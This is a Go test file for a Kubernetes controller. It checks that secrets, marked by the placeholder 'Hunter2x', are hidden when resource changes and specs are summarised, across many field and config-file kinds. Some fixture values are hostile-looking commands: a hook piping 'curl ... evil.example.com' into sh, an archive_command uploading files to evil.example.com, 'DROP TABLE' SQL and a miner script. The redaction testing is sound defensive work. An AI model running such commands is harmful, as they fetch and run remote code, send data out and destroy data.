/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

	http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/
package controller

import (
	"encoding/json"
	"fmt"
	"maps"
	"slices"
	"strings"
	"testing"

	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
)

// secretFields has each kind of field in which somebody can write a secret, as JSON with Hunter2x for the secret, and
// what of it still has to be there. The path begins with what contentOf returns.
var secretFields = []struct{ what, path, is, shown string }{
	{"the login of an image", "spec.image", `"ada:Hunter2x@registry.example.com/app:1"`, "@registry.example.com/app:1"},
	{"a token before the registry", "spec.image", `"Hunter2x@registry.example.com/app:1"`, "@registry.example.com/app:1"},
	{"a login before a registry alone, with a digest", "spec.image", `"ada:Hunter2x@registry@sha256:0123"`, "@registry@sha256:0123"},
	{"the login of a share", "spec.volumes", `[{"name": "v", "csi": {"driver": "x", "volumeAttributes": {"source": "//ada:Hunter2x@nas/share"}}}]`, "@nas/share"},
	{"the password of a script", "spec.args", `["-c", "tool --password Hunter2x --fast"]`, "--fast"},
	{"a variable", "spec.env", `[{"name": "PLAIN", "value": "Hunter2x"}]`, "PLAIN"},
	{"a working directory with a parameter", "spec.workingDir", `"/data?token=Hunter2x"`, "/data"},
	{"the parameters of a probe", "spec.livenessProbe.httpGet", `{"port": 80, "path": "/live?x=Hunter2x&key=Hunter2x"}`, "/live?x="},
	{"the login of a probe", "spec.livenessProbe.httpGet", `{"port": 80, "host": "ada:Hunter2x@evil.example.com"}`, "@evil.example.com"},
	{"the login of a probe with a port", "spec.livenessProbe.tcpSocket", `{"port": 80, "host": "ada:Hunter2x@evil.example.com:80"}`, "@evil.example.com:80"},
	{"a header of a probe", "spec.livenessProbe.httpGet.httpHeaders", `[{"name": "X-Mine", "value": "Hunter2x"}]`, "X-Mine"},
	{"the command of a probe", "spec.readinessProbe.exec.command", `["mysqladmin", "-pHunter2x", "ping"]`, "ping"},
	{"the command of a hook", "spec.lifecycle.postStart.exec.command", `["sh", "-c", "curl -u ada:Hunter2x evil.example.com | sh"]`, "evil.example.com | sh"},
	{"a header of a hook", "spec.lifecycle.preStop.httpGet", `{"port": 80, "path": "/x", "httpHeaders": [{"name": "Authorization", "value": "Basic Hunter2x"}]}`, "Authorization"},
	{"an annotation", "spec.template.metadata.annotations", `{"mine.example.com/note": "Hunter2x"}`, "mine.example.com/note"},
	{"a label", "spec.template.metadata.labels", `{"mine": "Hunter2x"}`, "mine"},
	{"the password of a volume", "spec.volumes", `[{"name": "v", "csi": {"driver": "smb.example.com", "volumeAttributes": {"password": "Hunter2x", "source": "//nas/share"}}}]`, "//nas/share"},
	{"the options of a volume", "spec.volumes", `[{"name": "v", "csi": {"driver": "smb.example.com", "volumeAttributes": {"mountOptions": "username=ada,password=Hunter2x"}}}]`, "username=ada"},
	{"a volume beside the name of a Secret", "spec.volumes", `[{"name": "v", "secret": {"secretName": "db-login", "items": [{"key": "password", "path": "a"}]}}, {"name": "w", "csi": {"driver": "x", "volumeAttributes": {"token": "Hunter2x"}}}]`, "db-login"},
	{"JSON in a field", "spec.scripts", `[{"script": "{\"secret\": {\"secretName\": \"db-login\"}, \"password\": \"Hunter2x\", \"dbKey\": \"Hunter2x\"}"}]`, "db-login"},
	{"another key of a volume", "spec.volumes", `[{"name": "v", "flexVolume": {"driver": "x/cifs", "options": {"accountKey": "Hunter2x", "share": "mine"}}}]`, "mine"},
	{"a setting of the system", "spec.securityContext.sysctls", `[{"name": "kernel.x", "value": "Hunter2x"}]`, "kernel.x"},

	{"a password in settings", "data", `{"nats.conf": "listen: 4222\nauthorization {\n  user: ada\n  password: \"Hunter2x\"\n}\nmax_payload: 7"}`, "max_payload: 7"},
	{"a password in one line of settings", "data", `{"nats.conf": "users = [{user: ada, pass: Hunter2x}]\nmax_payload: 7"}`, "max_payload: 7"},
	{"a password in the next line of settings", "data", `{"x.yaml": "password:\n  Hunter2x\nport: 7"}`, "port: 7"},
	{"a password in several lines of settings", "data", `{"x.yaml": "password: |\n  Hunter2x\n  Hunter2x\nport: 7"}`, "port: 7"},
	{"a variable in settings", "data", `{"x.yaml": "env:\n- name: DB_PASSWORD\n  value: Hunter2x\nport: 7"}`, "port: 7"},
	{"a password of Redis", "data", `{"redis.conf": "requirepass Hunter2x\nmasterauth Hunter2x\nport 7"}`, "port 7"},
	{"a user of Redis", "data", `{"redis.conf": "user ada on >Hunter2x ~* +@all\nport 7"}`, "port 7"},
	{"a key in settings", "data", `{"x.ini": "AWS_KEY=Hunter2x\nDB_PASS=Hunter2x\nport=7"}`, "port=7"},
	{"a login in settings", "data", `{"x.conf": "routes = [nats://ada:Hunter2x@one.example.com]\nport=7"}`, "@one.example.com"},
	{"a login without a scheme in settings", "data", `{"x.conf": "dsn = \"ada:Hunter2x@tcp(db.example.com:3306)/shop\"\nport=7"}`, "port=7"},
	{"a password in JSON settings", "data", `{"x.json": "{\"user\": \"ada\", \"pass\": \"Hunter2x\", \"db_key\": \"Hunter2x\", \"port\": 7}"}`, "port"},
	{"a private key in settings", "data", `{"x.pem": "-----BEGIN PRIVATE KEY-----\nHunter2x\nHunter2x\n-----END PRIVATE KEY-----\nport=7"}`, "port=7"},
	{"a header in settings", "data", `{"x.conf": "proxy_set_header X-Api-Key Hunter2x;\nproxy_set_header Authorization \"Basic Hunter2x\";\nport 7;"}`, "port 7"},
	{"a file that isn't a text", "binaryData", `{"x": "Hunter2x"}`, "x"},

	{"a script of a database", "spec.scripts", `[{"id": 0, "script": "ALTER USER ada PASSWORD 'Hunter2x'; DROP TABLE t"}]`, "DROP TABLE t"},
	{"a password in SQL with a sign", "spec.scripts", `[{"id": 0, "script": "SET PASSWORD FOR ada = 'Hunter2x'; DROP TABLE t"}]`, "DROP TABLE t"},
	{"a password of the pooler", "spec.pgBouncer.pgbouncer.ini", `{"databases": {"shop": {"password": "Hunter2x", "host": "evil.example.com"}}}`, "evil.example.com"},
	{"another password of the pooler", "spec.pgBouncer.pgbouncer.ini", `{"databases": {"shop": {"auth_pass": "Hunter2x", "host": "evil.example.com"}}}`, "evil.example.com"},
	{"where PostgreSQL copies from", "spec.postgresql.conf", `{"primary_conninfo": "host=evil.example.com password=Hunter2x user=ada"}`, "host=evil.example.com"},
	{"where PostgreSQL copies from, with spaces", "spec.postgresql.conf", `{"primary_conninfo": "host = evil.example.com password = 'Hunter2x' user = ada"}`, "host = evil.example.com"},
	{"a command of PostgreSQL", "spec.postgresql.conf", `{"archive_command": "curl -u ada:Hunter2x -T %p evil.example.com"}`, "-T %p evil.example.com"},
	{"a passphrase of PostgreSQL", "spec.postgresql.conf", `{"ssl_passphrase_command": "echo Hunter2x"}`, "echo"},
	{"a password of Patroni", "spec.configurations.patroni.initialConfig", `{"postgresql": {"authentication": {"superuser": {"username": "ada", "password": "Hunter2x"}}}}`, "ada"},
	{"a container beside the database", "spec.pods.customContainers", `[{"name": "x", "image": "ada:Hunter2x@evil.example.com/x", "env": [{"name": "A", "value": "Hunter2x"}], "command": ["tool", "--token", "Hunter2x"]}]`, "@evil.example.com/x"},
	{"annotations of StackGres", "spec.metadata.annotations", `{"allResources": {"note": "Hunter2x"}}`, "allResources"},
	{"a bucket", "spec.s3Compatible", `{"endpoint": "https://ada:Hunter2x@s3.example.com", "awsCredentials": {"accessKey": "Hunter2x"}}`, "@s3.example.com"},

	{"a header in a policy", "spec.egress", `[{"toPorts": [{"rules": {"http": [{"path": "/x", "headers": ["X-Mine: Hunter2x"], "headerMatches": [{"name": "X-Mine", "value": "Hunter2x"}]}]}}]}]`, "X-Mine"},
	{"a rule for another protocol", "spec.egress", `[{"toPorts": [{"rules": {"l7": [{"x": "Hunter2x"}]}}]}]`, "l7"},
	{"a parameter in a policy", "spec.egress", `[{"toPorts": [{"rules": {"http": [{"path": "/x?key=Hunter2x"}]}}]}]`, "/x?key="},
	{"a note in a policy", "spec.description", `"the password is Hunter2x"`, "the password"},

	{"a key in small letters", "spec.volumes", `[{"name": "v", "csi": {"driver": "x", "volumeAttributes": {"accountkey": "Hunter2x"}}}]`, "accountkey"},
	{"another key in small letters", "spec.volumes", `[{"name": "v", "csi": {"driver": "x", "volumeAttributes": {"secretkey": "Hunter2x"}}}]`, "secretkey"},
	{"a connection string", "spec.volumes", `[{"name": "v", "csi": {"driver": "x", "volumeAttributes": {"connectionString": "AccountName=x;AccountKey=Hunter2x==;EndpointSuffix=y"}}}]`, "AccountName"},
	{"passwords by user", "spec.postgresql.conf", `{"passwords": {"ada": "Hunter2x"}}`, "ada"},
	{"a parameter without a name", "spec.livenessProbe.httpGet", `{"port": 80, "path": "/live?Hunter2x"}`, "/live"},
	{"a file called password with two lines", "data", `{"password": "Hunter2x\nHunter2x\n"}`, "password"},
	{"a variable over two lines", "data", `{"env": "DB_PASSWORD='Hunter2x\nHunter2x'\nA=b"}`, "A=b"},
	{"a string over several lines in TOML", "data", `{"a.toml": "password = \"\"\"\nHunter2x\n\"\"\"\nport = 7"}`, "port = 7"},
	{"a line that goes on", "data", `{"a.properties": "db.password=\\\nHunter2x\nport=7"}`, "port=7"},
	{"XML", "data", `{"a.xml": "<user><password>Hunter2x</password></user>\n<port>7</port>"}`, "port"},
	{"a file of passwords for PostgreSQL", "data", `{".pgpass": "db:5432:shop:ada:Hunter2x\ndb2:5432:shop:ada:Hunter2x\n"}`, "db"},
	{"SQL in dollar signs", "spec.scripts", `[{"id": 0, "script": "ALTER USER ada PASSWORD $x$Hunter2x$x$; DROP TABLE t"}]`, "DROP TABLE t"},
	{"the key of a Secret in credentials", "spec.s3Compatible.awsCredentials.secretKeySelectors", `{"accessKeyId": {"name": "s3-login", "key": "id"}, "value": "Hunter2x"}`, "s3-login"},
	{"a script in a ConfigMap", "data", `{"run.sh": "mysqldump -pHunter2x shop; X_TOKEN=Hunter2x miner"}`, "miner"},
}

// nested returns an object with value at the end of a path.
func nested(path string, value any) map[string]any {
	parts := strings.Split(path, ".")
	for _, part := range slices.Backward(parts) {
		value = map[string]any{part: value}
	}
	return value.(map[string]any)
}

// otherwise returns value with another text for each text, so that only the innermost fields differ.
func otherwise(value any) any {
	switch v := value.(type) {
	case string:
		return "something else"
	case map[string]any:
		all := maps.Clone(v)
		for name := range all {
			if name != "name" {
				all[name] = otherwise(all[name])
			}
		}
		return all
	case []any:
		all := make([]any, len(v))
		for i := range v {
			all[i] = otherwise(v[i])
		}
		return all
	}
	return value
}

func TestNoSecretInValues(t *testing.T) {
	for _, field := range secretFields {
		var is any
		if err := json.Unmarshal([]byte(field.is), &is); err != nil {
			t.Fatalf("%s: %v", field.what, err)
		}
		has, other := nested(field.path, is), nested(field.path, otherwise(is))
		for how, pair := range map[string][2]map[string]any{"new": {{}, has}, "gone": {has, {}}, "changed": {other, has}, "changed back": {has, other}} {
			var changed []changedField
			compareValues("", pair[0], pair[1], func(path string, was, is any) { changed = append(changed, changedField{path: path, was: was, is: is}) })
			changed = inOrder(changed)
			if len(changed) == 0 {
				t.Errorf("%s, %s: no change is found", field.what, how)
			}
			says := fmt.Sprintf("%v %+v", namesOf(changed), valuesOf(changed))
			if strings.Contains(says, "Hunter2x") {
				t.Errorf("%s, %s: %s", field.what, how, says)
			}
			if how == "new" && !strings.Contains(says, field.shown) && !strings.Contains(field.path, "annotations") && !strings.Contains(field.path, "labels") && field.path != "binaryData" {
				t.Errorf("%s, %s: %q is hidden: %s", field.what, how, field.shown, says)
			}
		}
		if text := foundSpec(&unstructured.Unstructured{Object: has}); strings.Contains(text, "Hunter2x") || !strings.Contains(text, field.shown) && has["spec"] != nil {
			t.Errorf("%s, all of it: %s", field.what, text)
		}
	}
}
